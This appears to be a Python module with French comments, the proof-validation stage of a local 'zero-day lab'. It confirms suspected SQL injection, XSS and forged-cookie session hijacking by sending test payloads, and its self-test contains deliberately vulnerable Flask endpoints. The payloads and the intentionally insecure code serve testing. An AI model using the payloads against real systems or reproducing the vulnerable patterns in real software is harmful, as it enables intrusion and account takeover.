"""
CERVEAU C — le validateur de preuve.

Rôle : A (le fuzzer) et B (le raisonneur) ne font que SUSPECTER des failles.
Un soupçon n'est pas une preuve : un code HTTP 500 peut être un bug sans
rapport, un modèle de langage peut halluciner. Le validateur tranche, pour
chaque soupçon, en forgeant lui-même un PAYLOAD DE PREUVE et en l'envoyant à
la cible — sans jamais rien détruire — pour observer un comportement sans
AUCUNE ambiguïté possible.

Méthode, pour chaque type de faille :
  - SQLi  : preuve "booléenne" — un payload dont la condition est TOUJOURS
            VRAIE et un payload dont la condition est TOUJOURS FAUSSE doivent
            produire des réponses nettement différentes. Si c'est le cas,
            l'attaquant contrôle bel et bien la logique de la requête SQL.
            (Cette preuve ne dépend d'aucune connaissance du schéma de la
            base : elle marche à l'aveugle, comme un vrai attaquant.)
  - XSS   : preuve directe — un payload avec un marqueur unique doit
            ressortir TEL QUEL (non échappé) dans le HTML renvoyé. S'il est
            échappé (&lt;script&gt;...), ce n'est pas exploitable : faux positif.
  - Auth cassée : CONTRÔLE SYSTÉMATIQUE, indépendant des soupçons de A et B.
            Un chercheur en sécurité teste toujours les frontières
            d'authentification, même sans alerte préalable (c'est une classe
            de test standard : la manipulation d'identifiant de session).
            Ici : forcer le cookie de session à un petit entier SANS jamais
            s'être connecté, et voir si l'appli fait confiance à cette valeur.

Chaque vérification débouche sur un verdict : FAILLE CONFIRMÉE, FAUX POSITIF,
ou NON TESTABLE (ex: cible injoignable), toujours avec la preuve brute jointe.

Usage :
    python agent/validator.py --url http://127.0.0.1:8000
    python agent/validator.py --self-test     # teste les sondes sans le labo
"""

import argparse
import json
import os
import time
from dataclasses import dataclass, asdict, field

import requests

from route_linker import build_route_index, find_routes_for_finding, candidate_params


BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DEFAULT_FUZZER_IN = os.path.join(BASE_DIR, "..", "data", "findings_fuzzer.json")
DEFAULT_REASONER_IN = os.path.join(BASE_DIR, "..", "data", "findings_reasoner.json")
DEFAULT_OUT = os.path.join(BASE_DIR, "..", "data", "findings_validated.json")
DEFAULT_SOURCE = os.path.join(BASE_DIR, "..", "target")


@dataclass
class Verdict:
    target: str             # ex: "GET /search (param=q)"
    vuln_type: str
    verdict: str             # "FAILLE CONFIRMÉE" / "FAUX POSITIF" / "NON TESTABLE"
    suspected_by: list       # ["fuzzer", "reasoner", "validateur (contrôle systématique)"]
    reasoning: str
    proof: dict              # requêtes/réponses brutes qui justifient le verdict
    timestamp: float = field(default_factory=time.time)


# ---------------------------------------------------------------------------
# Étape 1 : rassembler les soupçons de A et B
# ---------------------------------------------------------------------------
def load_suspects(fuzzer_path, reasoner_path, source_dir=DEFAULT_SOURCE):
    """Construit la liste des (méthode, chemin, paramètre, type) à vérifier.

    Deux sources, désormais TOUTES DEUX capables de créer de vraies cibles
    de test (pas seulement de la corroboration) :

      - Le fuzzer (A) donne directement un emplacement RUNTIME (méthode,
        URL, paramètre) : on les prend tels quels.
      - Le raisonneur (B) ne connaît que des numéros de ligne dans le code.
        On les RÉSOUT en route Flask réelle avec route_linker (analyse
        statique par AST : quelle route rend ce template, ou contient
        cette ligne, et quels paramètres HTTP lit-elle ?). Une trouvaille
        de B peut donc désormais produire une cible qu'A n'a jamais
        suspectée — utile si le fuzzer n'a pas exploré cette route, ou pas
        deviné ce nom de paramètre.

    Quand la résolution échoue (route non trouvée, type non testable par
    une sonde), B sert au moins de corroboration textuelle par type, comme
    avant : ça renforce la confiance globale sans créer de cible.
    """
    suspects = {}

    def _add(method, path, param, vtype, who):
        key = (method, path, param, vtype)
        s = suspects.setdefault(key, {
            "method": method, "path": path, "param": param,
            "type": vtype, "suspected_by": set(),
        })
        s["suspected_by"].add(who)

    if os.path.exists(fuzzer_path):
        with open(fuzzer_path, "r", encoding="utf-8") as fh:
            fuzzer_findings = json.load(fh)
        for f in fuzzer_findings:
            for sig in f.get("signals", []):
                vtype = sig["type"]
                if vtype not in PROBES:
                    continue        # pas de sonde pour ce type -> on ignore
                _add(f["method"], f["path"], f["param"], vtype, "fuzzer")

    if os.path.exists(reasoner_path):
        with open(reasoner_path, "r", encoding="utf-8") as fh:
            reasoner_findings = json.load(fh)
        verified = [f for f in reasoner_findings if f.get("verified")]

        routes = build_route_index(source_dir)
        for f in verified:
            vtype = f["type"]
            if vtype not in PROBES:
                continue
            for route in find_routes_for_finding(f["file"], f["line"], routes):
                for method, param in candidate_params(route):
                    _add(method, route.path, param, vtype,
                        f"reasoner (L{f['line']} {f['file']} -> route)")

        reasoner_types = {f["type"] for f in verified}
        for key, s in suspects.items():
            if s["type"] in reasoner_types:
                s["suspected_by"].add("reasoner (corroboration par type)")

    return suspects


def _origin_label(suspected_by):
    """Étiquette courte, lisible dans un terminal ou une carte du dashboard,
    résumant QUI a produit cette cible de test. Distingue explicitement
    « B a résolu une ligne en route » (la nouveauté) de la simple
    corroboration par type, et du fuzzer."""
    has_route_link = any(s.startswith("reasoner (L") for s in suspected_by)
    labels = []
    if "fuzzer" in suspected_by:
        labels.append("A")
    if has_route_link:
        labels.append("B→route")
    elif "reasoner (corroboration par type)" in suspected_by:
        labels.append("B (corroboration)")
    if not labels:
        labels.append("?")
    return " + ".join(labels)


# ---------------------------------------------------------------------------
# Étape 2 : les sondes de preuve, une par type de faille
# ---------------------------------------------------------------------------
def _send(session, base_url, method, path, param, value, fixed=None):
    url = base_url.rstrip("/") + path
    data = dict(fixed or {})
    data[param] = value
    if method == "GET":
        return session.get(url, params=data, timeout=10)
    return session.post(url, data=data, timeout=10)


def probe_sqli(session, base_url, method, path, param, fixed=None):
    """Preuve booléenne d'injection SQL — ne suppose RIEN du schéma de la
    base. Un payload toujours-vrai et un payload toujours-faux doivent
    produire des réponses nettement différentes si l'entrée contrôle
    vraiment la requête SQL exécutée.

    Le commentaire SQL final ('-- ') neutralise tout ce que l'application
    aurait pu concaténer APRÈS notre entrée (ex: 'AND password = ...' dans
    un formulaire de connexion à deux champs). Sans lui, la technique
    booléenne peut donner un faux négatif : par exemple sur un champ
    'username' d'un login username+password, 'OR 1=1' sans commentaire
    reste neutralisé par le 'AND password = ...' qui suit, à cause des
    priorités SQL (AND avant OR) — observé en pratique sur ce labo."""
    true_payload = "' OR '1'='1' -- "
    false_payload = "' AND '1'='2' -- "
    try:
        r_true = _send(session, base_url, method, path, param, true_payload, fixed)
        r_false = _send(session, base_url, method, path, param, false_payload, fixed)
    except requests.RequestException as e:
        return "NON TESTABLE", f"Erreur réseau pendant la preuve : {e}", {}

    len_true, len_false = len(r_true.text), len(r_false.text)
    both_alive = r_true.status_code < 500 and r_false.status_code < 500
    diff_ratio = abs(len_true - len_false) / max(len_true, len_false, 1)

    proof = {
        "payload_toujours_vrai": true_payload,
        "payload_toujours_faux": false_payload,
        "status_vrai": r_true.status_code, "status_faux": r_false.status_code,
        "taille_vraie": len_true, "taille_fausse": len_false,
    }

    if both_alive and diff_ratio > 0.05 and len_true != len_false:
        return "FAILLE CONFIRMÉE", (
            f"La condition TOUJOURS VRAIE ({true_payload!r}) renvoie "
            f"{len_true} octets, la condition TOUJOURS FAUSSE "
            f"({false_payload!r}) en renvoie {len_false} : l'application "
            f"exécute une logique SQL différente selon l'entrée -> "
            f"l'attaquant contrôle la requête."
        ), proof

    return "FAUX POSITIF", (
        "Les réponses aux payloads vrai/faux sont quasi identiques : aucune "
        "preuve que l'entrée influence la logique SQL exécutée."
    ), proof


def probe_xss(session, base_url, method, path, param, fixed=None):
    """Preuve directe de XSS réfléchi ou stocké : le payload (avec un
    marqueur unique, pour éviter tout faux positif par coïncidence) doit
    ressortir TEL QUEL, non échappé, dans le HTML renvoyé."""
    marker = f"zdlab{int(time.time() * 1000) % 100000}"
    payload = f"<script>/*{marker}*/alert(1)</script>"

    try:
        r = _send(session, base_url, method, path, param, payload, fixed)
        # Pour un formulaire POST (ex: livre d'or), le payload est stocké :
        # il faut recharger la page en GET pour voir s'il ressort.
        page = session.get(base_url.rstrip("/") + path, timeout=10) if method == "POST" else r
    except requests.RequestException as e:
        return "NON TESTABLE", f"Erreur réseau pendant la preuve : {e}", {}

    body = page.text
    proof = {"payload": payload, "status": page.status_code}

    if payload in body:
        idx = body.find(payload)
        proof["extrait"] = body[max(0, idx - 40): idx + len(payload) + 40]
        return "FAILLE CONFIRMÉE", (
            f"Le payload {payload!r} apparaît TEL QUEL (non échappé) dans la "
            f"réponse HTML : un navigateur l'exécuterait réellement."
        ), proof

    escaped = payload.replace("<", "&lt;").replace(">", "&gt;")
    if escaped in body:
        return "FAUX POSITIF", (
            "Le payload est présent mais HTML-échappé par l'application "
            "(converti en &lt;script&gt;...) : un navigateur ne "
            "l'exécuterait pas."
        ), proof

    return "NON TESTABLE", (
        "Le payload n'apparaît pas du tout dans la réponse relue."
    ), proof


def probe_broken_auth(base_url):
    """Contrôle SYSTÉMATIQUE des frontières d'authentification, indépendant
    des soupçons de A et B : un chercheur teste toujours ce point, même sans
    alerte préalable, car c'est une classe de faille à fort impact et peu
    coûteuse à vérifier.

    Méthode : forcer le cookie de session à un petit identifiant numérique
    SANS JAMAIS s'être connecté. Si l'appli renvoie des données de compte
    (ex: la page /account), elle fait confiance au cookie sans le signer ni
    le vérifier -> usurpation d'identité triviale."""
    url = base_url.rstrip("/") + "/account"
    for candidate_id in (1, 2, 3):
        try:
            r = requests.get(url, cookies={"uid": str(candidate_id)}, timeout=10)
        except requests.RequestException as e:
            return "NON TESTABLE", f"Erreur réseau : {e}", {}
        if r.status_code == 200 and "Administrateur" in r.text:
            proof = {
                "cookie_force": f"uid={candidate_id}",
                "status": r.status_code,
                "extrait": r.text[:400],
            }
            return "FAILLE CONFIRMÉE", (
                f"En forçant le cookie 'uid={candidate_id}' SANS AUCUNE "
                f"connexion préalable, on accède à la page de compte comme "
                f"si on était authentifié : l'application fait confiance au "
                f"cookie sans le signer ni le vérifier (usurpation triviale)."
            ), proof

    return "FAUX POSITIF", (
        "Impossible d'accéder à /account en forçant un cookie 'uid' "
        "arbitraire sans authentification préalable."
    ), {}


# Types de faille pour lesquels on sait forger une preuve runtime.
PROBES = {
    "sqli": probe_sqli,
    "xss": probe_xss,
}


# ---------------------------------------------------------------------------
# Le validateur
# ---------------------------------------------------------------------------
class Validator:
    def __init__(self, base_url, verbose=True):
        self.base_url = base_url
        self.session = requests.Session()
        self.verbose = verbose
        self.verdicts = []

    def run(self, fuzzer_path=DEFAULT_FUZZER_IN, reasoner_path=DEFAULT_REASONER_IN,
            source_dir=DEFAULT_SOURCE):
        if not any(h in self.base_url for h in ("127.0.0.1", "localhost", "0.0.0.0")):
            raise SystemExit(
                "Refus : le validateur est réservé à une cible LOCALE "
                "(127.0.0.1 / localhost). C'est volontaire."
            )

        suspects = load_suspects(fuzzer_path, reasoner_path, source_dir)
        self._log(f"[validator] {len(suspects)} soupçon(s) de A/B à valider "
                  f"(types testables : {', '.join(PROBES)})")

        for (method, path, param, vtype), s in suspects.items():
            probe = PROBES[vtype]
            origin = _origin_label(s["suspected_by"])
            self._log(f"\n=== Validation : {method} {path} :: {param} ({vtype}) [origine: {origin}] ===")
            verdict, reasoning, proof = probe(self.session, self.base_url, method, path, param)
            self._record(f"{method} {path} (param={param})", vtype,
                        s["suspected_by"], verdict, reasoning, proof)

        # Contrôle systématique, qu'A ou B l'aient suspecté ou non.
        self._log("\n=== Contrôle systématique : frontières d'authentification (/account) "
                  "[origine: C (contrôle systématique)] ===")
        verdict, reasoning, proof = probe_broken_auth(self.base_url)
        self._record("GET /account (cookie: uid)", "broken-auth",
                    {"validateur (contrôle systématique)"}, verdict, reasoning, proof)

        n_confirmed = sum(1 for v in self.verdicts if v.verdict == "FAILLE CONFIRMÉE")
        self._log(f"\n[validator] terminé : {len(self.verdicts)} vérification(s), "
                  f"{n_confirmed} faille(s) CONFIRMÉE(S)")
        return self.verdicts

    def _record(self, target, vtype, suspected_by, verdict, reasoning, proof):
        v = Verdict(target=target, vuln_type=vtype, verdict=verdict,
                    suspected_by=sorted(suspected_by), reasoning=reasoning, proof=proof)
        self.verdicts.append(v)
        icon = {"FAILLE CONFIRMÉE": "🔴", "FAUX POSITIF": "⚪", "NON TESTABLE": "❓"}.get(verdict, "?")
        self._log(f"  {icon} {verdict} : {reasoning[:160]}")

    def save(self, path):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as fh:
            json.dump([asdict(v) for v in self.verdicts], fh, ensure_ascii=False, indent=2)
        self._log(f"[validator] résultats écrits dans {path}")

    def _log(self, msg):
        if self.verbose:
            print(msg)


# ---------------------------------------------------------------------------
# Auto-test SANS le vrai labo : on monte une mini-cible jetable en mémoire
# (une vulnérable, une saine) pour prouver que les sondes jugent bien.
# ---------------------------------------------------------------------------
def self_test():
    import sqlite3
    import threading
    from flask import Flask, request

    print("[self-test] démarrage d'une mini-cible jetable (vulnérable + saine)\n")

    app = Flask(__name__)
    conn = sqlite3.connect(":memory:", check_same_thread=False)
    conn.execute("CREATE TABLE t (name TEXT)")
    conn.execute("INSERT INTO t VALUES ('alice'), ('bob')")

    @app.route("/vuln")
    def vuln():
        q = request.args.get("q", "")
        sql = "SELECT name FROM t WHERE name = '" + q + "'"   # volontairement troué
        try:
            rows = conn.execute(sql).fetchall()
        except Exception as e:
            return str(e), 500
        return repr(rows)

    @app.route("/safe")
    def safe():
        q = request.args.get("q", "")
        rows = conn.execute("SELECT name FROM t WHERE name = ?", (q,)).fetchall()
        return repr(rows)

    @app.route("/xss_vuln")
    def xss_vuln():
        q = request.args.get("q", "")
        return f"<p>{q}</p>"                                   # volontairement troué

    @app.route("/xss_safe")
    def xss_safe():
        from markupsafe import escape
        q = request.args.get("q", "")
        return f"<p>{escape(q)}</p>"

    port = 58391
    server = threading.Thread(
        target=lambda: app.run(host="127.0.0.1", port=port, debug=False, use_reloader=False),
        daemon=True,
    )
    server.start()
    time.sleep(1.0)   # laisser Flask démarrer

    base_url = f"http://127.0.0.1:{port}"
    session = requests.Session()

    print("--- sonde SQLi sur /vuln (doit être CONFIRMÉE) ---")
    verdict, reasoning, _ = probe_sqli(session, base_url, "GET", "/vuln", "q")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAILLE CONFIRMÉE"

    print("--- sonde SQLi sur /safe (doit être FAUX POSITIF) ---")
    verdict, reasoning, _ = probe_sqli(session, base_url, "GET", "/safe", "q")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAUX POSITIF"

    print("--- sonde XSS sur /xss_vuln (doit être CONFIRMÉE) ---")
    verdict, reasoning, _ = probe_xss(session, base_url, "GET", "/xss_vuln", "q")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAILLE CONFIRMÉE"

    print("--- sonde XSS sur /xss_safe (doit être FAUX POSITIF) ---")
    verdict, reasoning, _ = probe_xss(session, base_url, "GET", "/xss_safe", "q")
    print(f"  -> {verdict} : {reasoning[:100]}")
    assert verdict == "FAUX POSITIF"

    print("\n[self-test] OK — les sondes distinguent bien le vulnérable du sain.")


# ---------------------------------------------------------------------------
# Entrée CLI
# ---------------------------------------------------------------------------
def main():
    parser = argparse.ArgumentParser(description="Validateur de preuve du labo zero-day (partie C)")
    parser.add_argument("--url", default="http://127.0.0.1:8000", help="URL de la cible LOCALE")
    parser.add_argument("--fuzzer-in", default=DEFAULT_FUZZER_IN)
    parser.add_argument("--reasoner-in", default=DEFAULT_REASONER_IN)
    parser.add_argument("--out", default=DEFAULT_OUT)
    parser.add_argument("--source", default=DEFAULT_SOURCE,
                        help="code source de la cible (pour résoudre les lignes de B en routes)")
    parser.add_argument("--self-test", action="store_true",
                        help="teste les sondes sur une mini-cible jetable et quitte")
    args = parser.parse_args()

    if args.self_test:
        self_test()
        return

    validator = Validator(args.url)
    validator.run(fuzzer_path=args.fuzzer_in, reasoner_path=args.reasoner_in,
                 source_dir=args.source)
    validator.save(args.out)


if __name__ == "__main__":
    main()
